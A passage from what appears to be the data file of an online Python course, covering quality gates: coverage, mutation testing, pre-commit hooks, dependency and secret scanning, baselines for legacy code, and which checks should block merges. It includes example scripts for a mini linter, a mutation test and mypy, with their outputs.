      p: ["`pytest --cov` counts which lines have run during the tests. A test without a single `assert` makes a line green just as well. So 100 % says: nothing crashed. It does **not** say that anybody looked at the results. In the case of the wrong price the coverage was 100 %, both branches had run, with 10 and with 60 minutes. The limit in between, 30 and 31, nobody had tried.",
          "In the other direction the number is honest: what has *not* run is certainly not tested. So read the report, not the percentage: is the missing part the error handling of the payment? Then write a test. Switch on `branch = true`, for with lines alone an `if` without `else` counts as complete although only one way was gone. And do not set a target of 95 % for the whole project; people reach it by testing getters. Useful is a demand on the **changed** lines, with `diff-cover`: whoever changes something, tests it."],
      c: ["warn","Executed is not checked. Coverage shows holes, not quality."], bad: ["test"], o: {"mem":{"l":"100 percent","c":["price(10); price(60) without an assert","coverage 100 %","checked: nothing"],"hl":[2]}},
      f: [["test","mem","bad","coverage 100 %"]], note: "[tool.coverage.run]  branch = true   ·   diff-cover coverage.xml --fail-under=90", m: ["price(10); price(60) without an assert","coverage 100 %","checked: nothing"] },
    { tag: "SOLUTION", n: "Test the tests", h: "How do you notice weak tests?", 
      p: ["Build a bug into your program and see whether a test becomes red. A **mutation test** does this by machine: `>` becomes `>=`, `+` becomes `-`, `30` becomes `31`, `return x` becomes `return None`. For each of these *mutants* the tests run. If one of them fails, the mutant is killed, good. If all remain green, it survives, and you have found a place where a bug would not be noticed. `minutes > 31` instead of `> 30` survived here, and that was the bug of Tuesday.",
          "Tools are **mutmut** and **cosmic-ray**. They are slow, because the tests run hundreds of times, so use them at night, and only for modules in which mistakes are expensive: prices, rights, billing. Not every survivor is a mistake: `>= 30` gives the same price at 30 minutes, so no test can kill it. The second way to better tests you know from the module on testing: **Hypothesis** thinks up the inputs itself and likes to try limits. A property such as \"a longer ride never costs less\" would have found this bug, too."],
      c: ["key","A mutant that survives = a bug that nobody would notice. At night, for the expensive modules."], on: ["test"], o: {"mem":{"l":"Test the tests","c":["> 30 becomes > 31, all tests stay green","mutant survives","nobody tests a ride of 31 minutes"],"hl":[2]}},
      f: [["test","mem","good","mutant survives"]], note: "mutmut run", m: ["> 30 becomes > 31, all tests stay green","mutant survives","nobody tests a ride of 31 minutes"] },
    { tag: "CONCEPT", n: "Before the commit", h: "What does pre-commit do?", 
      p: ["Git can start a program before each commit, a *hook*. The tool **pre-commit** manages these: a file `.pre-commit-config.yaml` lists them, `pre-commit install` sets them up, and from then on they run on the changed files only. If one fails, or changes a file, there is no commit. **prek** does the same with the same file, written in Rust and quicker. Good hooks are Ruff, its formatter, a search for keys, a check for large files, and `uv lock --check`.",
          "What takes more than three seconds does not belong in there. Otherwise everybody writes `git commit --no-verify`, and then the quick ones are lost as well. Types and tests rather belong before the push, or only into the pipeline. And since hooks can be skipped, the pipeline runs them again: `pre-commit run --all-files`. A trap: hooks have versions of their own. If Ruff in the hook is 0.15 and in `uv.lock` another one, they argue about a line for ever. Use a `local` hook with `uv run ruff`."],
      c: ["key","Hooks: under three seconds, only changed files. Convenience, not protection; the pipeline repeats them."], on: ["fast"], o: {"mem":{"l":"Before the commit","c":["a key AKIA… in settings.py","hook gitleaks","no commit, the key never leaves the laptop"],"hl":[2]}},
      f: [["fast","mem","good","hook gitleaks"]], note: "pre-commit install   ·   pre-commit run --all-files", m: ["a key AKIA… in settings.py","hook gitleaks","no commit, the key never leaves the laptop"] },
    { tag: "CONCEPT", n: "Security", h: "In which four places do you look?", 
      p: ["**Your code:** the `S` rules of Ruff, taken from Bandit, find `eval`, `shell=True`, SQL put together from text, `verify=False`. For deeper paths, from the input to the dangerous place, there are CodeQL and Semgrep. **The packages:** `pip-audit` or `uv audit`, still a preview in 2026, compares the lock file with a public list of known holes. **Secrets:** gitleaks looks for keys, in the whole history too. **The image:** Trivy or Grype look at the system packages under your program.",
          "Two of these have rules of their own. If a key was in the repository, it is burnt: **revoke it first**, then clean up; deleting the line changes nothing, for the history is copied everywhere. And check the packages not only at a change but every night, since new holes become known without your doing anything. So that you know in an emergency which services contain a certain package, create a parts list for each image, an **SBOM**. Then the question \"are we affected?\" takes a minute instead of two days."],
      c: ["key","Code, packages, secrets, image. Packages every night. A key found means: revoke at once."], on: ["safe"], o: {"mem":{"l":"Security","c":["a hole becomes known on Sunday","your last commit was on Friday","only a nightly run sees it"],"hl":[2]}},
      f: [["safe","mem","good","your last commit was on Friday"]], note: "uv export --format requirements-txt | pip-audit -r /dev/stdin --disable-pip", m: ["a hole becomes known on Sunday","your last commit was on Friday","only a nightly run sees it"] },
    { tag: "PROBLEM", n: "Too many alarms", h: "What do you do with 61 findings?", 
      p: ["A scanner on its first day reports 61 holes. If each of them blocks the pipeline, work stops, and on the third day somebody switches the scanner off. If none blocks, nobody reads them. So sort: is there a repaired version? Is it serious? And is the place **reachable**, do you use this function at all? A hole in the XML part of a library of which you only use the JSON part can wait until the next normal update. From 61 perhaps two remain, and those are done today.",
          "Exceptions get a reason and an **end date**, so that they do not become permanent. The best protection is boring: small updates every week by a bot, Renovate or Dependabot, instead of a large one each year. But not too quickly either: malicious versions of well-known packages are mostly discovered within hours or a few days. With `exclude-newer = \"7 days\"` uv takes nothing that is younger than a week. For a real security update you make an exception."],
      c: ["warn","If everything is an alarm, nothing is. Sort by: repairable, serious, reachable."], bad: ["safe"], o: {"mem":{"l":"Too many alarms","c":["61 found → 23 repairable → 9 serious","reachable from your code","2 to do today"],"hl":[2]}},
      f: [["safe","mem","bad","reachable from your code"]], note: "[tool.uv]  exclude-newer = \"7 days\"", m: ["61 found → 23 repairable → 9 serious","reachable from your code","2 to do today"] },
    { tag: "SOLUTION", n: "Old code", h: "How do you begin with 412 findings?", 
      p: ["Nobody repairs 412 places in one go, and nobody should: a change without a test in old code is a risk of its own. Use a **ratchet**. Write down the present findings as a *baseline*. From now on every **new** one is red, the known ones are only counted. If their number sinks, the baseline sinks too, and can never rise again. In this way the old code gets better wherever somebody works anyway, and the new code is clean from the first day.",
          "Ruff offers `--add-noqa`, which writes an exception at every present place, and `per-file-ignores` for whole folders. mypy has `overrides` for each module. For numbers such as the coverage of the changed lines ten lines of Python are enough. The order: first the format, in one commit; then `F` rules, these are often real bugs; then types for the most important module; then the rest. Per week a small step, always as a pull request of its own that contains nothing else."],
      c: ["key","Baseline: the old is tolerated, the new is not. It turns in one direction only."], on: ["code"], o: {"mem":{"l":"Old code","c":["412 findings on the first day","new: red, old: counted","after nine months 0, without a standstill"],"hl":[2]}},
      f: [["code","mem","good","new: red, old: counted"]], note: "ruff check --add-noqa .   # then every new finding is red", m: ["412 findings on the first day","new: red, old: counted","after nine months 0, without a standstill"] },
    { tag: "TRADE-OFF", n: "What blocks?", h: "When may a check stop the merge?", 
      p: ["A gate costs everybody time, on every change. So it must be **clear**, right or wrong and nothing in between; **quick**; and **repairable at once** by the one who sees it. Format, lint, types, tests and found secrets fulfil this. A hole without a repaired version does not: nobody can do anything, and everybody stands still. Numbers such as coverage or complexity belong as a comment into the pull request, where a human decides. Slow things run at night and create a ticket.",
          "Go through the gates once every half year. Which has not found anything in this time? Which is always skipped? Delete it without regret. And no tool replaces the second person: whether the price is *meant* like that, whether the name is understandable, whether this feature should exist at all, no gate says. But whoever does not have to look for blanks and forgotten imports any more has the head free for exactly these questions. That is the real gain."],
      c: ["key","Blocks only what is clear, quick and repairable at once. The rest informs. Delete what nobody heeds."], on: ["fast"], o: {"mem":{"l":"What blocks?","c":["hole without a repaired version blocks","nobody can merge","on the third day the scanner is switched off"],"hl":[2]}},
      f: [["fast","mem","good","nobody can merge"]], note: "required checks: quick, tests, secrets", m: ["hole without a repaired version blocks","nobody can merge","on the third day the scanner is switched off"] },
    { tag: "RECAP", n: "The gates", h: "What do you take along?", 
      p: ["Quick to slow: format and lint in the editor and at the commit, types and tests in the pull request, mutants and package holes at night. Settings in one file, the same tools everywhere, binding only in the pipeline. Coverage shows what is missing, mutants show what is weak. Keys that were found are revoked. Exceptions have a reason and an end. Old code gets a ratchet instead of a crusade. And only what is clear and repairable stops anybody.",
          "At the bike rental company the three bugs would not get through today: the type checker reports the `None`, the nightly audit the package, and a surviving mutant the limit of 30 minutes. The answer to a push still comes after 40 seconds. But one thing remains. On Friday a change passed all the gates and was wrong nevertheless: the new price table was correct, only nobody had thought of the holiday in the neighbouring town. Such things show only in real operation. How to get there **carefully** is the next lesson."],
      c: ["key","Each gate finds its own kind. What none of them finds, production shows. Carefully, please."], on: ["test"], o: {"mem":{"l":"The gates","c":["green, checked by two people","and still wrong","5 % of the customers see it first, not all"],"hl":[2]}},
      f: [["test","mem","good","and still wrong"]], note: "next: release strategies", m: ["green, checked by two people","and still wrong","5 % of the customers see it first, not all"] },
  ],
  code: { title: 'PYTHON', name: "mini_linter.py", src: `import ast, re
from collections import Counter

class Linter(ast.NodeVisitor):
    """Four rules as Ruff has them: patterns in the syntax tree, nothing is executed."""
    def __init__(self): self.found, self.imports, self.used = [], {}, set()
    def report(self, node, code, text): self.found.append((node.lineno, code, text))
    def visit_Import(self, node):
        for a in node.names: self.imports[(a.asname or a.name).split(".")[0]] = node
    visit_ImportFrom = visit_Import
    def visit_Name(self, node): self.used.add(node.id)
    def visit_FunctionDef(self, node):
        for d in node.args.defaults:
            if isinstance(d, (ast.List, ast.Dict, ast.Set)): self.report(d, "B006", "mutable default, shared by all calls")
        self.generic_visit(node)
    def visit_ExceptHandler(self, node):
        if node.type is None: self.report(node, "E722", "bare except catches Ctrl+C too")
        if all(isinstance(s, ast.Pass) for s in node.body): self.report(node, "S110", "the error is swallowed")
        self.generic_visit(node)
    def visit_Compare(self, node):
        if any(isinstance(o, (ast.Eq, ast.NotEq)) and isinstance(c, ast.Constant) and c.value is None for o, c in zip(node.ops, node.comparators)):
            self.report(node, "E711", "compare with None by 'is'")
        self.generic_visit(node)

def lint(source):
    linter = Linter(); linter.visit(ast.parse(source))
    for name, node in linter.imports.items():
        if name not in linter.used: linter.report(node, "F401", f"{name} is imported but not used")
    lines = source.splitlines()
    for line, code, text in sorted(linter.found):
        allowed = re.search(r"# noqa: ([A-Z0-9, ]+)", lines[line - 1])
        if not (allowed and code in re.split(r"[ ,]+", allowed[1])): yield line, code, text

CODE = """import os, json
import sys  # noqa: F401

def add(ride, rides=[]):
    try:
        rides.append(json.loads(ride))
    except:
        pass
    if ride == None: return []
    return rides
"""
findings = list(lint(CODE))
for line, code, text in findings: print(f"line {line:2}  {code}  {text}")

baseline = Counter(code for _, code, _ in findings)                     # the ratchet: this many are tolerated
later = CODE.replace("import os, json", "import json") + "\\ndef stop(at={}): return at\\n"
known, new = [], []
for line, code, text in lint(later):
    (known if baseline[code] > 0 else new).append((line, code)); baseline[code] -= 1
print("\\nafter the next change: known", known, "| new", new, "→", "red" if new else "green")`, out: `line  1  F401  os is imported but not used
line  4  B006  mutable default, shared by all calls
line  7  E722  bare except catches Ctrl+C too
line  7  S110  the error is swallowed
line  9  E711  compare with None by 'is'

after the next change: known [(4, 'B006'), (7, 'E722'), (7, 'S110'), (9, 'E711')] | new [(12, 'B006')] → red
` },
  codes: [{ title: 'PYTHON', name: "test_the_tests.py", src: `import ast, copy, sys

SOURCE = """
def price(minutes):
    if minutes > 30:
        return 1 + (minutes - 30) * 0.1
    return 1
"""
def load(tree):
    space = {}; exec(compile(tree, "price.py", "exec"), space); return space["price"]

def coverage(test, price):
    """Which lines of price run during the test?"""
    code, seen = price.__code__, set()
    def trace(frame, event, arg):
        if frame.f_code is code:
            if event == "line": seen.add(frame.f_lineno)
            return trace
    old = sys.gettrace(); sys.settrace(trace)
    try: test(price)
    finally: sys.settrace(old)
    lines = {n.lineno for n in ast.walk(ast.parse(SOURCE)) if isinstance(n, ast.stmt) and not isinstance(n, ast.FunctionDef)}
    return len(seen & lines) / len(lines)

def mutants(tree):
    """Each copy contains exactly one small bug."""
    for i, node in enumerate(ast.walk(tree)):
        def changed(change):
            new = copy.deepcopy(tree); change(list(ast.walk(new))[i]); return new
        if isinstance(node, ast.Compare) and isinstance(node.ops[0], ast.Gt):
            yield "minutes >= 30", changed(lambda n: n.ops.__setitem__(0, ast.GtE()))
            yield "minutes < 30", changed(lambda n: n.ops.__setitem__(0, ast.Lt()))
        if isinstance(node, ast.BinOp) and type(node.op) in (ast.Add, ast.Mult, ast.Sub):
            other = {ast.Add: ast.Sub, ast.Mult: ast.Div, ast.Sub: ast.Add}[type(node.op)]
            yield f"{ast.unparse(node)} with {other.__name__}", changed(lambda n: setattr(n, "op", other()))
        if isinstance(node, ast.Constant): yield f"{node.value} → {node.value + 1} (line {node.lineno})", changed(lambda n: setattr(n, "value", n.value + 1))

def without_assert(p): p(10); p(60)
def usual(p): assert p(10) == 1; assert p(60) == 4
def with_limits(p): usual(p); assert p(30) == 1; assert abs(p(31) - 1.1) < 1e-9

tree = ast.parse(SOURCE)
for test in (without_assert, usual, with_limits):
    alive = []
    for name, mutant in mutants(tree):
        try: test(load(mutant)); alive.append(name)
        except AssertionError: pass
    total = len(list(mutants(tree)))
    print(f"{test.__name__:15} coverage {coverage(test, load(tree)):.0%}   mutants killed {total - len(alive)}/{total}", *(f"\\n     survives: {a}" for a in alive[:3]))
print("The last one is equivalent: at exactly 30 minutes both give 1. No test can kill it.")`, out: `without_assert  coverage 100%   mutants killed 0/10 
     survives: minutes >= 30 
     survives: minutes < 30 
     survives: 1 → 2 (line 5)
usual           coverage 100%   mutants killed 8/10 
     survives: minutes >= 30 
     survives: 30 → 31 (line 3)
with_limits     coverage 100%   mutants killed 9/10 
     survives: minutes >= 30
The last one is equivalent: at exactly 30 minutes both give 1. No test can kill it.
` }, { title: 'PYTHON', name: "types_as_a_gate.py", lib: "mypy", src: `import tempfile
from pathlib import Path
from mypy import api

HEAD = """
from dataclasses import dataclass
import json

@dataclass
class Ride:
    id: int
    price: float

RIDES = {811: Ride(811, 2.5)}
def find(id: int) -> Ride | None:
    return RIDES.get(id)
"""
versions = {
    "without asking": "def total(id: int) -> float:\\n    return find(id).price + 1\\n",
    "asked": "def total(id: int) -> float:\\n    ride = find(id)\\n    if ride is None: raise LookupError(id)\\n    return ride.price + 1\\n",
    "Any from json": "def total(text: str) -> float:\\n    ride = json.loads(text)\\n    return ride.prise + 1  # misspelt\\n",
}
with tempfile.TemporaryDirectory() as folder:
    files = {name: Path(folder) / f"rides_{i}.py" for i, name in enumerate(versions)}
    for name, file in files.items(): file.write_text(HEAD + versions[name])
    for options in ([], ["--strict"]):
        out, _, code = api.run([*map(str, files.values()), "--cache-dir", str(Path(folder) / "cache"), "--no-error-summary", *options])
        print("strict:" if options else "normal:", "exit code", code)
        for name, file in files.items():
            errors = [line.split("error: ")[1] for line in out.splitlines() if file.name in line and "error: " in line]
            print(f"  {name:15}", errors[0] if errors else "nothing")`, out: `normal: exit code 1
  without asking  Item "None" of "Ride | None" has no attribute "price"  [union-attr]
  asked           nothing
  Any from json   nothing
strict: exit code 1
  without asking  Item "None" of "Ride | None" has no attribute "price"  [union-attr]
  asked           nothing
  Any from json   Returning Any from function declared to return "float"  [no-any-return]
` }, { title: 'PYTHON', name: "settings.toml", norun: true, src: `# ---- pyproject.toml ----
[tool.ruff]
line-length = 120
target-version = "py314"

[tool.ruff.lint]
select = ["F", "E", "W", "I", "B", "UP", "S", "ASYNC", "DTZ", "RUF100"]
[tool.ruff.lint.per-file-ignores]
"tests/**" = ["S101"]                                              # assert is the point there

[tool.mypy]
strict = true
warn_unreachable = true
[[tool.mypy.overrides]]
module = "rides.legacy.*"                                          # becomes shorter from month to month
disallow_untyped_defs = false

[tool.coverage.run]
branch = true

[tool.uv]
exclude-newer = "7 days"

# ---- .pre-commit-config.yaml ----
# repos:
#   - repo: local                                                  # the versions from uv.lock, not others
#     hooks:
#       - {id: ruff,   name: ruff,   entry: uv run ruff check --fix, language: system, types: [python]}
#       - {id: format, name: format, entry: uv run ruff format,      language: system, types: [python]}
#       - {id: lock,   name: lock,   entry: uv lock --check, language: system, pass_filenames: false, files: ^pyproject.toml$}
#   - repo: https://github.com/gitleaks/gitleaks
#     rev: <fixed version>
#     hooks: [{id: gitleaks}]
#
# ---- nightly run ----
#   on: {schedule: [{cron: "17 3 * * *"}]}
#   steps: … uv sync --locked · pip-audit · mutmut run · trivy image …` }],
  quiz: [["The coverage is 100 %. What do you know for certain?",["All results are checked","Each line has run at least once","There are no bugs"],1,"A test without an assert covers lines as well."],["A key for the cloud has been committed and pushed. What comes first?",["Delete the line","Make the repository private","Revoke the key"],2,"It is in the history and perhaps copied already."],["How do you introduce a linter with 412 findings in old code?",["With a baseline: only new findings are red","With one large pull request","Not at all"],0,"The ratchet turns in one direction only."]],
  cheat: ["Order: editor → commit (< 3 s) → pull request (minutes) → night. Binding is only the pipeline.","`ruff format --check .` · `ruff check .` with F, E, I, B, UP, then S, ASYNC, DTZ. `# noqa: RULE - reason`.","One type checker as the gate, strict by module, `# type: ignore[code]`, beware of `Any`.","Coverage with `branch = true` shows holes, not quality. Demand it for changed lines.","Mutation test: a surviving mutant is a bug nobody would notice. At night, for prices and rights.","pre-commit / prek: convenience; the pipeline repeats it. Same versions as in `uv.lock`.","Security: Ruff S, pip-audit nightly, gitleaks, image scanner, SBOM. Key found → revoke first.","Old code: baseline, new findings are red. A gate must be clear, quick, repairable."],
}),
/* == end quality-gates-python == */
};
